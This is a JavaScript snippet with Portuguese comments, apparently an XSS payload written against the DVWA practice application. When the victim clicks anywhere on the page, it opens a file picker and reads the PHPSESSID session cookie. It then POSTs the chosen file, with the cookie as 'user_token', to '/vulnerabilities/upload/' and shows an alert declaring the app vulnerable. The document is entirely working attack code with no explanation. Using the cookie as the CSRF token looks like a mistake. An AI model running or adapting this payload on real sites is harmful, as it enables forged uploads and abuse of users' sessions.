// Salva tudo num listener (precisa de interação do usuário)
document.addEventListener('click', function trigger() {
    const input = document.createElement('input');
    input.type = 'file';

    input.onchange = () => {
        // Replica os campos do formulário em "/vulnerabilities/upload"
        const formData = new FormData();
        formData.append('MAX_FILE_SIZE', '100000');
        formData.append('uploaded', input.files[0]);
        formData.append('Upload', 'Upload');
        
        // Captura o cookie PHPSESSID
        const token = document.cookie.split('; ').find(row => row.startsWith('PHPSESSID='))?.split('=')[1];
        formData.append('user_token', token);

        fetch('/vulnerabilities/upload/', { method: 'POST', body: formData })
            .then(res => res.text())
            .then(data => console.log("Resposta: ", data));
    };

    input.click();
    
    document.removeEventListener('click', trigger);
}, { once: true });

alert("Este aplicativo está vulnerável, parsa.")
